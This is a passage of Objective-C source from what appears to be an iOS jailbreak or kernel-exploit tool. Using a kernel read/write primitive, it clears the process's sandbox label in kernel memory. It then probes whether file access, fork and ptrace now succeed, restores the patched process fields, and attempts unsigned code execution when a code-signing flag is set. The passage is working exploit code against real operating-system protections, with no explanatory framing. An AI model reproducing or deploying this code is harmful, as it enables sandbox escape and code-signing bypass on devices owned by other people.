      int pt0 = ptrace(0 /*PT_TRACE_ME*/, getpid(), NULL, 0); int pte0 = errno;
      TXMP1_LOG(@"P1Z7 BASELINE sbFile=%d sbFork=%d opendirVar=%d ptraceTraceMe=%d errno=%d", sbFile0, sbFork0, op0, pt0, pte0);

      uint64_t origLflagQ = TXMP1Read64(selfProc + 0x448);
      uint64_t origDf0Q = TXMP1Read64(selfProc + 0xdf0);
      uint64_t origPpidQ = TXMP1Read64(selfProc + 0x460);
      BOOL safeToWrite = (crLabel >= gKmapMin && origSlotVal != 0 && sbCrLabel != crLabel);
      TXMP1_LOG(@"P1Z7 safeToWrite=%d", safeToWrite);

      if (safeToWrite) {
          struct sigaction sa; memset(&sa, 0, sizeof(sa)); sa.sa_handler = P1rSigHandler;
          sigaction(SIGSEGV, &sa, NULL); sigaction(SIGBUS, &sa, NULL); sigaction(SIGILL, &sa, NULL);

          volatile BOOL needRestore = NO;
          int j1 = sigsetjmp(gP1rJmp, 1);
          if (j1 == 0) {
              int wr = krw_ane_write64(slotAddr, 0);
              uint64_t rb = TXMP1Read64(slotAddr);
              if (rb == 0) needRestore = YES;
              TXMP1_LOG(@"P1Z7 CLEAR krw_kwrite64 ret=%d readback=%#llx", wr, (unsigned long long)rb);
              if (rb == 0) {
                  int sbFile1 = sbCheck ? sbCheck(getpid(), "file-read-data", 1, "/private/var") : -999;
                  int sbFork1 = sbCheck ? sbCheck(getpid(), "process-fork", 0) : -999;
                  DIR* d1 = opendir("/private/var");
                  int op1 = d1 ? 1 : 0; if (d1) closedir(d1);
                  TXMP1_LOG(@"P1Z7 AFTER-CLEAR sbFile=%d sbFork=%d opendirVar=%d", sbFile1, sbFork1, op1);

                  // Quick harmless fork test (child exits immediately with status 7)
                  errno = 0;
                  pid_t fp = fork();
                  if (fp == 0) { _exit(7); }
                  int fe = errno;
                  TXMP1_LOG(@"P1Z7 FORK ret=%d errno=%d", (int)fp, fe);
                  if (fp > 0) {
                      int stc = 0; pid_t wp = waitpid(fp, &stc, 0);
                      TXMP1_LOG(@"P1Z7 FORK child reaped wp=%d status=%#x", (int)wp, stc);
                  }

                  errno = 0;
                  int pt1 = ptrace(0 /*PT_TRACE_ME*/, getpid(), NULL, 0); int pte1 = errno;
                  TXMP1_LOG(@"P1Z7 AFTER-CLEAR ptrace(PT_TRACE_ME) ret=%d errno=%d", pt1, pte1);
                  P1z7LogState("after-pt-while-cleared", txmAS, procRO, selfProc);
              }
          } else {
              TXMP1_LOG(@"P1Z7 CAUGHT signal=%d during clear/test block", j1);
          }

          int j2 = sigsetjmp(gP1rJmp, 1);
          if (j2 == 0) {
              if (needRestore || TXMP1Read64(slotAddr) == 0) {
                  int rw = krw_ane_write64(slotAddr, origSlotVal);
                  uint64_t rb2 = TXMP1Read64(slotAddr);
                  TXMP1_LOG(@"P1Z7 RESTORE slot krw_kwrite64 ret=%d readback=%#llx match=%d", rw, (unsigned long long)rb2, rb2 == origSlotVal);
              }
              uint64_t curLQ = TXMP1Read64(selfProc + 0x448);
              if (curLQ != origLflagQ) krw_ane_write64(selfProc + 0x448, origLflagQ);
              uint64_t curD = TXMP1Read64(selfProc + 0xdf0);
              if (curD != origDf0Q) krw_ane_write64(selfProc + 0xdf0, origDf0Q);
              uint64_t curP = TXMP1Read64(selfProc + 0x460);
              if (curP != origPpidQ) krw_ane_write64(selfProc + 0x460, origPpidQ);
              TXMP1_LOG(@"P1Z7 RESTORE flags 448=%#llx->%#llx df0=%#llx->%#llx 460=%#llx->%#llx",
                        (unsigned long long)curLQ, (unsigned long long)TXMP1Read64(selfProc + 0x448),
                        (unsigned long long)curD, (unsigned long long)TXMP1Read64(selfProc + 0xdf0),
                        (unsigned long long)curP, (unsigned long long)TXMP1Read64(selfProc + 0x460));
          } else {
              TXMP1_LOG(@"P1Z7 CAUGHT signal=%d during restore", j2);
          }

          P1z7LogState("post-restore", txmAS, procRO, selfProc);
          uint8_t abFinal = 0; TXMP1Read(txmAS + 0x30, &abFinal, 1);
          if (abFinal == 1) {
              TXMP1_LOG(@"P1Z7 allowByte==1! Running POSTEXEC unsigned code tests...");
              P1rPostExecAll(map);
          } else {
              TXMP1_LOG(@"P1Z7 allowByte still %u after PT_TRACE_ME", abFinal);
          }
      }

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d v1z7b finished", ds);
      finish(ds == KRWStatusOK);
    });
}
